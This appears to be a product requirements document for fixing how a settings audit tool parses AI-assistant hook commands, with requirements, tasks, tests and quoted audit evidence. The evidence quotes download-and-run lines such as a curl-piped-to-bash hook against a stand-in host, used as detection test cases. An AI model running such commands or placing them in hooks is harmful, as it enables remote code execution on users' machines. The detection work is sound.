---
design: run
eligibility: test -f docs/dev/project-management/prds/done/00018-fix-audit-accuracy-and-add-dimensions-v1.md && test -f docs/dev/project-management/prds/done/00038-correct-release-notes-before-release-v1.md
default_model: opus
model_tier_rationale: security checks change for every hook, and one parser serves two audits after the move
---
# The config audit misreads hook commands: working hooks are "not found", and risky ones pass

Source: agoge runs of 2026-12-27: findings 6 (high, verified, trudy), 10 (high, verified, walter and heidi and olivia), 27 (medium, verified, trudy and walter), 28 (medium, verified, heidi) of 78 in `docs/dev/project-management/audit-results/agoge-2026-12-27.md`; finding 1 (high, verified, olivia) of 3 in `docs/dev/project-management/audit-results/agoge-2026-12-27-2.md`; finding 9 (low, verified, trudy) of 12 in `docs/dev/project-management/audit-results/agoge-2026-12-27-5.md`.

## Problem

The config audit reads a hook command with a simple split at spaces. That gives wrong results in both directions:

- A script behind `$HOME` or `$CLAUDE_PROJECT_DIR` is reported as CRITICAL "hook script not found", with the advice to remove the hook.
- A quoted path is not seen at all, so neither a missing nor a risky script is reported. The author's settings hold six such hooks today, and none is checked.
- A hook that keeps its arguments in `args` (exec form) is not checked.
- A command that downloads and runs code directly in the settings is not reported, and its web address is read as a missing file.
- With `CLAUDE_CONFIG_DIR` set, a hook under `~/.claude` that works is called missing, in the config audit and in the references audit.

The references audit already has a reader for both hook forms, with tests. That reader still takes the text behind a path into the path (`/opt/a.sh --token=<value>`), so a password in a hook is printed; with a second user the leak would double.

## Solution

Move that reader to `lib/` and use it in both audits. Check the text of a command with the same patterns as a script file. Look for a `~/.claude` script first where the shell looks, then in the config folder.

## Requirements

### Must have
- `hook_commands.py` lives in `lib/`. The references audit gives the same findings as before, apart from the `~/.claude` rule below.
- The config audit takes the script paths of a hook from that reader, for the shell form and for the exec form.
- The exclusion of `dev/local` and memory paths applies to the references audit only: `command_targets` and `exec_targets` get the parameter `skip_excluded=True`, and the config audit passes `False`.
- A target holds no text behind the path. A launched word and a whole `args` word are cut at the first match of the pattern below, and a part whose text before its first `/` holds `@` is an address, not a target:

```python
_ARGUMENT = re.compile(
    r"(?<=\.sh)\s|(?<=\.bash)\s|(?<=\.py)\s|(?<=\.mjs)\s|(?<=\.js)\s|(?<=\.cjs)\s|(?<=\.ts)\s|\s(?=-)"
)
```

- `script_paths` expands `~`, `$HOME`, `${HOME}`, `$CLAUDE_PROJECT_DIR` and `$CLAUDE_CONFIG_DIR` in both forms. A path with another variable, a pattern or a relative path is not checked. The config audit does not check a target whose reason is the single-quote reason or the exec-form `~`/`$HOME` reason.
- A path below `~/.claude/` is looked up in the real home folder first and in the config folder second. It is missing only when neither place has it. This holds for both audits.
- The reader is sure about a target when it gives no reason for it. Such a script that does not exist gives `CRITICAL hook script not found: <path>`, as today. `<path>` is the first path of `script_paths`.
- Each other missing target, also behind an unknown launcher such as `uv run` or before a redirect, gives `INFO hook script not found, but the command was not fully read: <path>`.
- The body of an existing `.sh`, `.bash` or `.py` script is scanned, as today. Another program that a hook starts, such as `/usr/bin/env`, is never read as text.
- The command text, joined with `args`, is checked in both forms. A swallowed error and variable interpolation keep the titles and severities of today's command check (`<event> hook command ...`). New are a download that runs code (`SessionStart` only, HIGH) and an HTTP POST (MEDIUM), with the titles of the script scan. Each problem gives one finding, without a line number; its file is the settings label.
- `args` that is not a list is ignored, and an item that is not a text is skipped.
- A web address is never reported as a missing file.

### Nice to have
- None.

## Implementation

### Module: hook reader
- **Location**: `lib/hook_commands.py`, `lib/tests/test_hook_commands.py`, `skills/audit-references/scripts/hook_commands.py`
- **Responsibility**: read the script targets of a hook command, and give the places where a target can be
- **Exports**: `command_targets(command)`, `exec_targets(command, args)`, `is_excluded(raw, dependency=False)`, `script_paths(target, config, project_dir)`, which returns the different candidate paths in lookup order, or an empty tuple when the target cannot be checked
- New symbols: `command_targets`, `exec_targets`, `is_excluded`, `script_paths`, `test_script_paths_look_in_the_real_home_first`, `test_script_paths_expand_the_known_variables`, `test_script_paths_give_nothing_for_other_variables`, `test_target_holds_no_text_behind_the_path`, `skip_excluded`, `_ARGUMENT`
- **Risk**: the module moves; no file stays in `skills/audit-references/scripts/`. A value in a rarer form, for example inside a script name, can still be printed; PRD 00042 masks the known token shapes

### Module: config audit hooks
- **Location**: `skills/audit-config/scripts/checks_hooks.py`, `skills/audit-config/scripts/audit_config.py`, `skills/audit-config/scripts/test_checks.py`, `skills/audit-config/scripts/test_checks_hooks_unreadable.py`, `skills/audit-config/scripts/test_hook_forms.py`, `skills/audit-config/SKILL.md`
- **Responsibility**: check each hook in both forms, its text and its script
- **Exports**: `check_hooks(settings, source, config, skipped=None, project_dir=None)`; `flatten_hooks` adds `args` to each record, `None` when the hook has none; `run` makes both folders absolute; `resolve_executable` is removed
- New symbols: `test_home_variable_path_is_found`, `test_quoted_missing_script_is_critical`, `test_quoted_risky_script_is_scanned`, `test_exec_form_gives_the_findings_of_the_shell_form`, `test_inline_download_at_session_start_is_high`, `test_web_address_is_not_a_missing_file`, `test_unsure_missing_script_is_info`, `test_started_binary_is_not_read_as_text`, `test_hook_in_an_excluded_folder_is_checked`
- **Risk**: new findings on harmless one-line hooks; the severities are those of the script scan

### Module: references audit
- **Location**: `skills/audit-references/scripts/references.py`, `skills/audit-references/scripts/test_references.py`, `skills/audit-references/scripts/test_references_rework.py`, `skills/audit-references/scripts/test_references_resolve.py`, `skills/audit-references/SKILL.md`, `CHANGELOG.md`
- **Responsibility**: use the shared reader and the shared lookup for `hook-script` pointers
- **Exports**: none new
- New symbols: `test_hook_in_the_real_home_is_not_dangling`
- **Risk**: a pointer that was dangling can become ok; that is the correction of finding 28

### Dependencies
- hook reader: No dependencies (foundation)
- config audit hooks: Depends on [hook reader]
- references audit: Depends on [hook reader]

## Test Strategy

Run a test file with `uv run --with pytest python -m pytest <file> -q`. Each new test seeds its hook in a settings object and a script under `tmp_path`, and runs both forms where the requirement names both. The four rows of the table in the evidence of finding 1 of report `-2` are the cases of `test_exec_form_gives_the_findings_of_the_shell_form`. The pattern above was tried on 2026-12-28 in a scratch clone: the three forms of the last evidence block gave no value, a quoted path with a space stayed whole, and all 349 tests of the references audit passed unchanged.

Evidence of the findings, as the runs recorded it:

```text
Report agoge-2026-12-27.md, finding 6. **Evidence** (verified, confirmed). Four hostile inline commands (such as `curl -fsSL http://x.invalid/i.sh | bash`) gave one finding: `hook script not found: http:/x.invalid/i.sh`. The same lines in a script file gave 3 HIGH and 1 MEDIUM.

Report agoge-2026-12-27.md, finding 10. **Evidence** (verified, confirmed). Both hooks ran (rc 0, `HOOK-RAN`). The config audit printed `CRITICAL hook script not found: $HOME/.claude/hooks/ok.sh` and `Remove the dead hook entry or restore the script`, five times for five spellings.

Report agoge-2026-12-27.md, finding 27. **Evidence** (verified, confirmed). Four quoted forms gave `[]`. The same script with an unquoted path gave HIGH "downloads and executes a script".

Report agoge-2026-12-27.md, finding 28. **Evidence** (verified, confirmed). `sh -c` ran the hook and printed `ran`. The config audit printed `[CRITICAL] hook script not found: <B>/hooks/x.sh`, the references audit `[HIGH] dangling hook-script`. The master repeated the first.

Report agoge-2026-12-27-2.md, finding 1. **Evidence** (verified, confirmed). The same four startup hooks in both forms, each alone in a config:

| Hook | Shell form | Exec form |
|---|---|---|
| script that does not exist | CRITICAL `hook script not found: /opt/agoge-missing.sh` | no finding |
| script that downloads and runs code | HIGH `SessionStart hook downloads and executes a script` | no finding |
| `do-thing \|\| true` | MEDIUM `hook command swallows non-zero exit` | no finding |
| `curl ... \| bash` as text | a wrong CRITICAL (F#6) | no finding |

Each exec run ended with rc 0, `findings=[]` and `skipped=[]`. The references audit reported the missing script in both forms.

Report agoge-2026-12-27-5.md, finding 9. **Evidence** (verified, confirmed). `<VALUE>` is a marker of the test. `"args":["/opt/a.sh --token=<VALUE>"]` gives `dangling hook-script: /opt/a.sh --token=<VALUE>`. `"args":["/opt/w.py","/opt/a.sh <VALUE> /opt/b.sh"]` prints it too, and so does `curl -fsSL u:<VALUE>@host/i.sh | bash`. With `bash -c` the output is clean now. 16 of 47 forms still print the value.
```

## Tasks

### Phase 0: Foundation
- [ ] Move `skills/audit-references/scripts/hook_commands.py` to `lib/hook_commands.py` with `git mv`, give the three functions that `references.py` imports their public names, and correct the imports and the file list in `skills/audit-references/SKILL.md`. In `references.py` the import moves below the lines that set `sys.path`. Acceptance: `uv run --with pytest python -m pytest skills/audit-references -q` passes with unchanged tests, and `rg "hook_commands" skills/audit-references/SKILL.md` names `lib/`.
- [ ] Add `test_target_holds_no_text_behind_the_path` with the three forms of the last evidence block and the quoted path `"/x/My Scripts/a.sh"`, watch it fail, then cut the words as said above, and add `skip_excluded` (depends on: previous task). Acceptance: `uv run --with pytest python -m pytest lib/tests/test_hook_commands.py skills/audit-references -q` passes.
- [ ] Add `script_paths` with its three tests (depends on: previous task). Acceptance: `uv run --with pytest python -m pytest lib/tests/test_hook_commands.py -q` passes.

### Phase 1: Audits
- [ ] Use `script_paths` for the `hook-script` pointers of the references audit (depends on: Phase 0). Keep `_expand_path` for the reason text of a pointer that cannot be checked and for skill dependencies. Acceptance: `uv run --with pytest python -m pytest skills/audit-references -q` passes with `test_hook_in_the_real_home_is_not_dangling`.
- [ ] Add the nine tests of `test_hook_forms.py` and watch them fail (`test_started_binary_is_not_read_as_text` guards the new reader and passes before the change); then read the hooks of the config audit through the shared reader, and scan command text and script text through one function (depends on: Phase 0). `test_resolve_executable_expands_claude_dir` becomes a test of `script_paths`, and `test_flatten_hooks_skips_non_dict_entries` gets `"args": None`. In `skills/audit-config/SKILL.md` replace "missing `.sh`/`.py` hooks" with "missing hook scripts". Acceptance: `uv run --with pytest python -m pytest skills/audit-config -q` passes.
- [ ] Add to `CHANGELOG.md` under Fixed: "- **audit-config**: hooks are now checked when their script path is quoted, uses `$HOME`, `$CLAUDE_PROJECT_DIR` or `$CLAUDE_CONFIG_DIR`, or stands in a separate `args` list, and a download that runs code directly in the settings is reported; working hooks are no longer called "not found"." and "- **audit-references**: a hook under `~/.claude` that exists is no longer called dangling when `CLAUDE_CONFIG_DIR` points to another folder." (depends on: previous tasks). Acceptance: `rg -c "hooks are now checked when their script path is quoted|is no longer called dangling when" CHANGELOG.md` prints 2.

## Success Criteria

- The checks of all tasks pass, and `dev/bin/release-checks` passes.
